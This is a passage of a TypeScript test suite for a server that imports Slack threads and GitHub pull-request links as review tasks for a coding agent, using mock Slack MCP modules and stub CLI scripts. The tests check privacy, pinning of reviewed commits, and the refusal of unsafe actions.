    const fixture = path.join(tmp.piHome, "reply.json");
    fs.mkdirSync(modules, { recursive: true });
    fs.renameSync(bin, path.join(pkg, "dist", "cli.js"));
    fs.symlinkSync(path.join(pkg, "dist", "cli.js"), bin);
    fs.writeFileSync(
      path.join(pkg, "package.json"),
      JSON.stringify({
        name: "@earendil-works/pi-coding-agent",
        type: "module",
      }),
    );
    fs.writeFileSync(
      path.join(modules, "config.js"),
      `
      import fs from "node:fs";
      export function loadMcpConfig({ agentDir, projectTrusted }) {
        if (projectTrusted !== false || process.env.SLACK_BOT_TOKEN) throw Error();
        const config = JSON.parse(fs.readFileSync(agentDir + "/reply.json"));
        return {servers:[{name:"slack",scope:"global",config}]};
      }
      export const getMcpToolExposure = (config, name) => config.exposure ?? "direct";
    `,
    );
    fs.writeFileSync(
      path.join(modules, "runtime.js"),
      `
      import fs from "node:fs";
      export class McpOAuthCredentialStore {}
      export const createDefaultTransport = () => {};
      export class McpServerConnection {
        tools = [{ name: "slack_read_thread" }, { name: "slack_send_message" }];
        constructor({entry}) { this.cfg = entry.config; }
        async getClient() {
          if (this.cfg.login) { this.state = "needs-auth"; throw Error("private-message-sentinel"); }
        }
        async callTool(name, args) {
          fs.appendFileSync(process.env.PI_CODING_AGENT_DIR + "/../calls.jsonl", JSON.stringify({name, args}) + "\\n");
          const data = args.cursor ? this.cfg.next : this.cfg;
          return {isError: this.cfg.isError, content:[{ type: "text", text: JSON.stringify({
            messages: data.messages, pagination_info: data.pagination ?? "There are no more messages in this thread."
          }) }]};
        }
        async close() {}
      }
    `,
    );
    const description =
      "review https://example.slack.com/archives/C0123/p1700000000000001";
    const messages =
      "Channel: #support (C0123)\n\n=== THREAD PARENT MESSAGE ===\nFrom: Test\nTime: Now\nMessage TS: 1700000000.000001\n> private-message-sentinel <" +
      reviewUrl +
      "|PR>";
    const respond = (extra = {}) =>
      fs.writeFileSync(
        fixture,
        JSON.stringify({
          url: "https://mcp.slack.com/mcp",
          messages,
          ...extra,
        }),
      );
    respond();
    return { description, messages, respond, calls };
  }

  it("imports an entire Slack thread from a reply, deduplicates parent links and refuses bot lookups", async () => {
    const { description, messages, respond, calls } = mockSlackMcp();
    const urls = [
      description.slice("review ".length).replace("000001", "000002") +
        "?thread_ts=1700000000.000001&cid=C0123",
    ];
    const action = { kind: "import", projectId: "demo", urls };
    await up(true, { SLACK_BOT_TOKEN: "never-pass-through" });
    headers["X-Workgraph-Client"] = "slack";
    expect((await submit(action)).status).toBe(400);
    delete headers["X-Workgraph-Client"];
    expect(fs.existsSync(calls)).toBe(false);
    const before = listIssues(dir)!.length;
    expect((await submit(action)).status).toBe(409);
    expect(listIssues(dir)).toHaveLength(before);
    const long = "x".repeat(100_101);
    respond({
      pagination: "Use the following cursor: next-page",
      messages:
        messages +
        "\n\n=== REPLY 1 ===\nFrom: Lee\nReply TS: 1700000000.000002\n> Fix the example\n> Keep the table",
      next: {
        messages:
          messages +
          "\n\n=== REPLY 2 ===\nFrom: Jo\nReply TS: 1700000000.000003\n> " +
          long +
          "\n> End of the thread",
      },
    });
    const r = await submit(action);
    expect(r.status).toBe(200);
    expect(r.body.results[0].sourceRef).toBe("slack:C0123/p1700000000000001");
    const issue = stored(dir, r.body.results[0].issueId);
    expect(issue.title).toContain("private-message-sentinel");
    expect(issue.description!.split("private-message-sentinel")).toHaveLength(
      2,
    );
    expect(issue.description).toContain(
      "Lee · 1700000000.000002\nFix the example\nKeep the table",
    );
    expect(issue.description).toContain(
      "Jo · 1700000000.000003\n" + long + "\nEnd of the thread",
    );
    expect(
      (await get("/projects/demo/issues/" + issue.id)).description,
    ).toContain("End of the thread");
    const reads = fs
      .readFileSync(calls, "utf8")
      .trim()
      .split("\n")
      .map((line) => JSON.parse(line));
    expect(reads.at(-1).args).toEqual({
      channel_id: "C0123",
      message_ts: "1700000000.000001",
      response_format: "detailed",
      limit: 1000,
      cursor: "next-page",
    });
    const repeat = await submit({
      ...action,
      urls: [description.slice("review ".length)],
    });
    expect(repeat.body.results[0].outcome).toBe("existing");
    expect(listIssues(dir)).toHaveLength(before + 1);
  });

  it("previews only the distinct visible PRs from a Slack message without disclosing the message", async () => {
    const { urls } = batchFixture();
    const { description, messages, respond } = mockSlackMcp();
    respond({
      messages: messages + " <" + urls[1] + "|" + urls[2] + "> " + urls[0],
    });
    await up(true);
    const previewed = await preview({ description });
    expect(previewed.via).toBe("slack");
    const action = previewed.choices[0].action;
    expect(action.kind).toBe("review-batch");
    expect(action.items.map((i: any) => i.url)).toEqual(urls.slice(0, 2));
    expect(action.description).toBe("review " + urls.slice(0, 2).join("\n"));
    expect(JSON.stringify(previewed)).not.toContain("private-message-sentinel");
    expect((await get("/work")).issues.some((i: any) => i.task)).toBe(false);
  });
  it("previews Slack links through Pi alone and submits only the pinned GitHub review", async () => {
    const { add } = namedReviewFixture();
    const { description, messages, respond, calls } = mockSlackMcp();
    await up(true, { SLACK_BOT_TOKEN: "never-pass-through" });
    expect((await get("/meta")).capabilities).toContain("slack-review-links");
    expect((await submit(add)).status).toBe(200);
    const direct = await preview({ description: reviewUrl });
    headers["X-Workgraph-Client"] = "slack";
    expect((await preview({ description })).message).toContain("GitHub PR URL");
    expect(await preview({ description: reviewUrl })).toEqual(direct);
    delete headers["X-Workgraph-Client"];
    expect(
      (await preview({ description, scratch: true })).choices[0].action.kind,
    ).toBe("run");
    expect(fs.existsSync(calls)).toBe(false);
    const resolved = await preview({ description });
    expect(resolved).toEqual({ ...direct, via: "slack" });
    expect(JSON.parse(fs.readFileSync(calls, "utf8"))).toEqual({
      name: "slack_read_thread",
      args: {
        channel_id: "C0123",
        message_ts: "1700000000.000001",
        response_format: "detailed",
        limit: 1,
      },
    });
    // A changing message must not redirect a previously confirmed review.
    respond({ messages: messages + "\n> " + reviewUrl + "1" });
    const result = await submit(resolved.choices[0].action);
    expect(result.status).toBe(200);
    const detail = await waitFor(result.body.results[0].issueId, "delivered");
    expect(detail.result).toBe("Read source");
    expect(JSON.stringify(detail)).not.toMatch(
      /private-message-sentinel|slack\.com/,
    );
    expect(fs.readFileSync(calls, "utf8").trim().split("\n")).toHaveLength(1);
    for (const [fields, error] of [
      [
        { messages: messages + "\n> " + reviewUrl + "1" },
        "Cannot verify one open PR",
      ],
      [{ isError: true }, "could not read"],
      [{ login: true }, "pi mcp login slack"],
      [{ exposure: "hidden" }, "Enable slack_read_thread"],
      [{ url: "https://example.org/mcp" }, "Enable slack_read_thread"],
    ] as const) {
      respond(fields);
      const failure = await preview({ description });
      expect(failure.message).toContain(error);
      expect(JSON.stringify(failure)).not.toMatch(
        /private-message-sentinel|slack\.com/,
      );
      expect(failure.choices).toBeUndefined();
    }
  });

  it("previews local edits and starts a distinct workflow only on the reviewed commit", async () => {
    const { checkout, git, add } = namedReviewFixture();
    const gh = path.join(tmp.root, "gh");
    const stub = fs.readFileSync(gh, "utf8");
    const head = git("rev-parse", "HEAD");
    fs.writeFileSync(gh, stub.replaceAll("b".repeat(40), head));
    await up(true);
    const single = await preview({
      description: "can you review " + reviewUrl + "/changes ?",
    });
    expect(single.choices[0].action).toMatchObject({
      kind: "review",
      url: reviewUrl,
      headSha: head,
    });
    const patchOnly = await submit(
      (await preview({ description: reviewUrl })).choices[0].action,
    );
    const patch = await waitFor(patchOnly.body.results[0].issueId, "delivered");
    expect((await submit(add)).status).toBe(200);
    expect(
      (
        await preview({
          reviewTarget: patch.issue.target,
          description: "Fix the test",
        })
      ).choices,
    ).toBeUndefined();
    const review = await submit(
      (await preview({ description: reviewUrl })).choices[0].action,
    );
    const original = await waitFor(review.body.results[0].issueId, "delivered");
    const follow = await submit({
      kind: "follow-up",
      target: original.issue.target,
      instructions: "Which test should I change?",
    });
    expect(follow.status).toBe(200);
    const answered = await waitFor(original.issue.target.issueId, "delivered");
    const reviewTarget = answered.issue.target;
    const req = { description: "Fix that test", reviewTarget };
    const count = (await get("/work")).issues.length;
    const { action, location } = (await preview(req)).choices[0];
    expect(location).toBe(checkout);
    expect(action).toMatchObject({
      kind: "review-edits",
      target: reviewTarget,
      instructions: req.description,
      headSha: head,
      url: reviewUrl,
    });
    expect((await get("/work")).issues).toHaveLength(count);
    headers["X-Workgraph-Client"] = "slack";
    try {
      expect((await preview(req)).choices).toBeUndefined();
      expect((await submit(action)).status).toBe(403);
    } finally {
      delete headers["X-Workgraph-Client"];
    }
    for (const extra of [
      { paths: [dir] },
      { scratch: true },
      { readOnly: true },
      { after: ["task"] },
    ])
      expect((await preview({ ...req, ...extra })).choices).toBeUndefined();
    for (const change of [
      { workspaceVersion: "wrong" },
      { headSha: "d".repeat(40) },
      { target: { ...reviewTarget, version: "new" } },
      { instructions: "push" },
      { instructions: "fix and push" },
      { instructions: "merge it" },
    ])
      expect((await submit({ ...action, ...change })).status).toBe(409);
    fs.writeFileSync(gh, stub);
    expect((await submit(action)).status).toBe(409);
    expect((await get("/work")).issues).toHaveLength(count);
    fs.writeFileSync(gh, stub.replaceAll("b".repeat(40), head));
    fs.writeFileSync(path.join(checkout, "notes.txt"), "later commit");
    git("commit", "-am", "Later change");
    fs.writeFileSync(path.join(checkout, "notes.txt"), "uncommitted");
    const key = randomUUID();
    const accepted = await submit(action, key);
    expect(accepted.status, JSON.stringify(accepted.body)).toBe(200);
    expect(await submit(action, key)).toEqual(accepted);
    const id = accepted.body.results[0].issueId;
    expect(id).not.toBe(reviewTarget.issueId);
    const edit = await waitFor(id, "decision");
    expect(edit.issue.task.mode).toBe("workflow");
    expect(edit.issue.task.editSource).toEqual({
      issueId: reviewTarget.issueId,
      headSha: head,
    });
    expect(original.issue.task.editSource).toBeUndefined();
    expect(edit.issue.attention.summary).toContain("No check detected");
    // A second submission is a different command, but the edit request
    // still has a live checkout. Don't create another one.
    expect((await submit(action)).body.results).toEqual([
      { projectId: "tasks", issueId: id, outcome: "existing" },
    ]);
    expect((await get("/work")).issues).toHaveLength(count + 1);
    expect(edit.issue.actions).not.toContain("deliver");
    expect(edit.workspace).not.toBe(checkout);
    expect(
      fs.readFileSync(path.join(edit.workspace, "notes.txt"), "utf8"),
    ).toBe("original\n");
    expect(fs.readFileSync(path.join(checkout, "notes.txt"), "utf8")).toBe(
      "uncommitted",
    );
    expect(
      (await waitFor(reviewTarget.issueId, "delivered")).issue.target,
    ).toEqual(reviewTarget);
    expect((await get("/work")).projects).toHaveLength(1);
    const launch = async (description: string) => {
      const choice = (await preview({ description, reviewTarget })).choices[0];
      return (await submit(choice.action)).body.results[0];
    };
    const first = await launch("can you make and push those fixes");
    expect(first.issueId).not.toBe(id);
    expect(await launch("can you make and push those edits")).toEqual({
      ...first,
      outcome: "existing",
    });
    expect((await launch("can you make those edits")).issueId).not.toBe(
      first.issueId,
    );
    expect(
      (await launch("can you make and push those MEDIUM edits")).issueId,
    ).not.toBe(first.issueId);
    // The fixture does not install pi-workgraph. Verify the handoff in
    // the copy's issue store before the missing coordinator stops it.
    expect(
      (
        await submit({
          kind: "answer",
          target: edit.issue.target,
          decisionId: edit.issue.attention.decisionId,
          instructions: "/check make test",
        })
      ).status,
    ).toBe(200);
    const stopped = await waitFor(id, "failed");
    expect(stopped.issue.attention.summary).toContain(
      "pi-workgraph is not installed",
    );
    const [item] = listIssues(edit.workspace)!;
    expect(item!.description).toContain("Fix that test");
    expect(item!.description).toContain("Read source");
    expect(item!.description).toContain("Which test should I change?");
    expect(item!.description).not.toContain("/check");
    expect(item!.metadata.workgraph_check).toBe("make test");
    expect(fs.existsSync(path.join(checkout, ".workgraph"))).toBe(false);
  }, 15000);

  it.each(["start", "answer", "resubmit"])(
    "verifies scoped review edits in the changed package on %s",
    async (how) => {
      const { checkout, git, add } = namedReviewFixture();
      const oldHead = git("rev-parse", "HEAD");
      const dir = path.join(checkout, "packages/docs");
      fs.mkdirSync(dir, { recursive: true });
      fs.writeFileSync(
        path.join(dir, "package.json"),
        JSON.stringify({ scripts: { test: "node --test" } }),
      );
      fs.writeFileSync(path.join(dir, "package-lock.json"), "{}");
      fs.writeFileSync(path.join(dir, "guide.md"), "# Guide");
      git("add", "packages");
      git("commit", "-qm", "Add guide");
      const head = git("rev-parse", "HEAD");
      const pi = path.join(tmp.root, "pi");
      fs.writeFileSync(
        pi,
        fs.readFileSync(pi, "utf8").replaceAll(oldHead, head),
      );
      const gh = path.join(tmp.root, "gh");
      const stub = fs.readFileSync(gh, "utf8").replaceAll("b".repeat(40), head);
      const report = (count: number) =>
        fs.writeFileSync(
          gh,
          stub.replaceAll(
            '"state":"OPEN"',
            '"state":"OPEN","files":[{"path":"packages/docs/guide.md"}],"changedFiles":' +
              count,
          ),
        );
      // A partial list must not cause just one package to be checked.
      report(how === "start" ? 1 : 2);
      await up(true);
      expect((await submit(add)).status).toBe(200);
      const reviewed = await submit(
        (await preview({ description: reviewUrl })).choices[0].action,
      );
      const original = await waitFor(
        reviewed.body.results[0].issueId,
        "delivered",
      );
      const countBeforeEdit = (await get("/work")).issues.length;
      const description = "Handle all the MEDIUM/LOW work";
      const { action } = (
        await preview({ reviewTarget: original.issue.target, description })
      ).choices[0];
      const started = await submit(action);
      expect(started.status).toBe(200);
      const id = started.body.results[0].issueId;
      if (how !== "start") {
        const pending = await waitFor(id, "decision");
        const answer = {
          kind: "answer",
          target: pending.issue.target,
          decisionId: pending.issue.attention.decisionId,
          instructions: "/check   auto",
        };
        expect((await submit(answer)).status).toBe(409);
        report(1);
        const accepted = await submit(how === "answer" ? answer : action);
        expect(accepted.status, JSON.stringify(accepted.body)).toBe(200);
        expect(accepted.body.results[0].issueId).toBe(id);
      }
      // This fixture has no coordinator. Check the actual handoff on disk.
      const stopped = await waitFor(id, "failed");
      expect(stopped.issue.attention.summary).toContain(
        "pi-workgraph is not installed",
      );
      const [item] = listIssues(stopped.workspace)!;
      expect(item!.metadata.workgraph_check).toBe(
        "(cd packages/docs && (test -f node_modules/.package-lock.json || npm ci) && npm test)",
      );
      expect(item!.description).toContain(description);
      expect(item!.description).toContain("severity filters");
      expect(item!.description).toContain("Read source");
      expect(item!.description).not.toContain("/check");
      expect((await get("/work")).issues).toHaveLength(countBeforeEdit + 1);
      expect(fs.existsSync(path.join(checkout, ".workgraph"))).toBe(false);
    },
    15000,
  );

  it("uses a named checkout for a read-only review without subscribing, polling or starting a coordinator", async () => {
    const { checkout, git, add } = namedReviewFixture();
    const config = path.join(tmp.root, "workspaces.json");
    fs.writeFileSync(
      config,
      JSON.stringify({ roots: [tmp.root], custom: true }),
    );
    await up(true);
    const before = await get("/work");
    expect((await get("/workspaces")).workspaces).toEqual([]);
    const patch = (await preview({ description: reviewUrl })).choices[0];
    expect(patch.label).toBe("Private review · patch only");
    const key = randomUUID();
    const saved = await submit(add, key);
    expect(saved.status).toBe(200);
    expect(await submit(add, key)).toEqual(saved);
    expect(JSON.parse(fs.readFileSync(config, "utf8"))).toEqual({
      roots: [tmp.root],
      custom: true,
      aliases: { [add.name]: checkout },
    });
    expect((await submit({ ...add, name: "Platform-monorepo" })).status).toBe(
      409,
    );
    const list = await get("/workspaces");
    check("Workspaces", list);
    expect(list.workspaces).toMatchObject([
      {
        name: add.name,
        path: checkout,
        review: true,
        githubRepository: "Example/Platform",
      },
    ]);
    expect((await submit(patch.action)).status).toBe(409);
    const choice = (await preview({ description: "review " + reviewUrl }))
      .choices[0];
    expect(choice.label).toBe("Private review · read-only checkout");
    const action = choice.action;
    expect(action).toMatchObject({
      kind: "review",
      projectId: "tasks",
      url: reviewUrl,
      workspaceVersion: expect.any(String),
    });
    const [resolved] = await get(
      "/review-targets?url=" + encodeURIComponent(reviewUrl),
    );
    expect({ ...resolved, kind: "review" }).toEqual(action);
    const branch = "/review-targets?headRepository=example%2Fplatform&branch=";
    expect(await get(branch + "feature")).toEqual([resolved]);
    expect(await get(branch + "other")).toEqual([]);
    expect(
      (await submit({ ...action, workspaceVersion: "forged" })).status,
    ).toBe(409);
    expect((await submit({ ...action, path: dir })).status).toBe(400);
    const result = await submit(action);
    expect(result.status).toBe(200);
    const detail = await waitFor(result.body.results[0].issueId, "delivered");
    expect(detail.result).toBe("Read source");
    expect(JSON.stringify(detail)).not.toContain("sample PR description");
    expect(detail.issue.task).toMatchObject({
      mode: "inspect",
      paths: [checkout],
      reviewContext: { kind: "local", commit: git("rev-parse", "HEAD") },
    });
    expect(detail.issue.actions).toEqual([
      "follow-up",
      "close",
      "review-again",
    ]);
    expect((await get("/work")).projects.map((p: any) => p.projectId)).toEqual(
      before.projects.map((p: any) => p.projectId),
    );
    expect(fs.existsSync(path.join(checkout, ".workgraph"))).toBe(false);
    expect(git("status", "--porcelain")).toBe("");
    const remove = {
      kind: "workspace-remove",
      name: add.name,
      version: list.workspaces[0].version,
    };
    expect((await submit({ ...remove, version: "old" })).status).toBe(409);
    expect((await submit(remove)).status).toBe(200);
    expect((await submit(action)).status).toBe(409);
    expect(
      (
        await submit({
          kind: "follow-up",
          target: detail.issue.target,
          instructions: "Check docs",
        })
      ).status,
    ).toBe(409);
    expect(git("status", "--porcelain")).toBe("");
    expect((await get("/workspaces")).workspaces).toEqual([]);
    expect(await get(branch + "feature")).toEqual([]);
  }, 15000);

  it("keeps untrusted, lookalike, and ambiguous checkouts out of patch reviews", async () => {
    const { checkout, git, add } = namedReviewFixture();
    const second = tmp.repo("other/platform"),
      other = committed(second);
    other("remote", "add", "origin", "https://github.com/example/platform.git");
    await up(true);
    const nested = path.join(checkout, "src");
    fs.mkdirSync(nested);
    expect((await submit({ ...add, path: nested })).status).toBe(400);
    expect((await submit(add)).status).toBe(200);
    const plan = async () =>
      (await preview({ description: reviewUrl })).choices[0].action;
    const first = await plan();
    expect(first.workspaceVersion).toBeTruthy();
    git(
      "remote",
      "set-url",
      "origin",
      "https://github.com/not-example/platform.git",
    );
    expect((await plan()).workspaceVersion).toBeUndefined();
    expect((await submit(first)).status).toBe(409);
    git("remote", "set-url", "origin", "git@github.com:Example/Platform.git");
    expect(
      (await submit({ ...add, name: "alternative", path: second })).status,
    ).toBe(200);
    expect(
      (await get("/workspaces")).workspaces.every((w: any) => !w.review),
    ).toBe(true);
    const fallback = await plan();
    expect(fallback.workspaceVersion).toBeUndefined();
    const accepted = await submit(fallback);
    const detail = await waitFor(accepted.body.results[0].issueId, "delivered");
    expect(detail.result).toBe("Patch only");
    other("remote", "remove", "origin");
    const follow = await submit({
      kind: "follow-up",
      target: detail.issue.target,
      instructions: "Continue",
    });
    expect(follow.status).toBe(200);
    const again = await waitFor(detail.issue.target.issueId, "delivered");
    expect(again.result).toBe("Patch only");
    expect(again.issue.task.paths).toEqual([]);
  }, 15000);

  it("checks the named workspace again after the patch download", async () => {
    const { add } = namedReviewFixture(
      `if [ ! -e '${tmp.root}/removed' ]; then
        echo '{}' > '${path.join(tmp.root, "workspaces.json")}'
        touch '${tmp.root}/removed'
      fi`,
    );
    await up(true);
    expect((await submit(add)).status).toBe(200);
    const action = (await preview({ description: reviewUrl })).choices[0]
      .action;
    expect(action.workspaceVersion).toBeTruthy();
    const response = await submit(action);
    const detail = await waitFor(response.body.results[0].issueId, "failed");
    expect(detail.issue.attention.summary).toMatch(
      /workspace changed.*resume this card/i,
    );
    expect(detail.result).toBeUndefined();
    // Resuming does not silently fall back to a patch-only review.
    const resume = { kind: "resume", target: detail.issue.target };
    expect((await submit(resume)).status).toBe(409);
    expect((await submit(add)).status).toBe(200);
    expect((await submit(resume)).status).toBe(200);
    const retried = await waitFor(detail.issue.target.issueId, "delivered");
    expect(retried.result).toBe("Read source");
    expect(retried.issue.pullRequest.headSha).toEqual(action.headSha);
    expect(retried.issue.task.paths).toEqual([add.path]);
  });

  it("pins unsubscribed PRs, checks the head again and gives the patch reviewer no tools", async () => {
    const url = "https://github.com/example/new/pull/17",
      head = "b".repeat(40);
    const gh = path.join(tmp.root, "gh");
    const setup = (sha: string) =>
      fs.writeFileSync(
        gh,
        `#!/bin/sh
case "$1 $2" in
 "pr view") echo '{"url":"${url}","state":"OPEN","headRefOid":"${sha}"}' ;;
 "pr diff") echo 'test_patch_contents' ;;
 *) exit 1 ;;
esac
`,
      );
    setup(head);
    fs.writeFileSync(
      path.join(tmp.root, "pi"),
      `#!/bin/sh
case " $* " in *" --no-tools "*) ;; *) exit 1;; esac
grep -q test_patch_contents || exit 1
echo '{"type":"message_end","message":{"role":"assistant","model":"test","usage":{"input":5,"output":2,"cost":{"total":0.07}},"content":[{"type":"text","text":"Reviewed"}]}}'
`,
    );
    await up(true);
    const plans = await preview({ description: "Review " + url });
    expect(plans.choices[0].action).toEqual({
      kind: "review",
      projectId: "tasks",
      url,
      headSha: head,
    });
    const review = plans.choices[0].action;
    setup("c".repeat(40));
    expect((await submit(review)).status).toBe(409);
    setup(head);
    const response = await submit(review);
    expect(response.status).toBe(200);
    const detail = await waitFor(response.body.results[0].issueId, "delivered");
    expect(detail.result).toBe("Reviewed");
    expect(detail.issue.actions).not.toContain("merge");
    expect(JSON.stringify(detail)).not.toContain("test_patch_contents");
    const stats = await get("/stats");
    expect(stats.reviews).toEqual({ completed: 1, failed: 0 });
    expect(stats.totals.reviewed).toBe(0);
    expect(stats.cost).toMatchObject({ priced: 1, usd: 0.07, tokens: 7 });
    const brief = await get("/brief");
    expect(brief.cost).toEqual(stats.cost);
    const ack = await fetch(base + "/brief/read", {
      method: "POST",
      headers,
      body: JSON.stringify({ hostId, cursor: brief.cursor }),
    });
    expect(ack.ok).toBe(true);
    expect((await get("/brief")).cost.usd).toBeNull();
    expect((await get("/brief?hours=1")).cost).toEqual(stats.cost);
    expect((await get("/stats")).cost).toEqual(stats.cost);
    expect((await get("/work")).projects).toHaveLength(1);
  });
  it("refuses previews and run commands on observers", async () => {
    await up();
    expect((await preview({})).code).toBe("forbidden");
    expect((await submit({ kind: "run" })).status).toBe(403);
    expect(fs.existsSync(path.join(tmp.root, "spawned"))).toBe(false);
  });
});
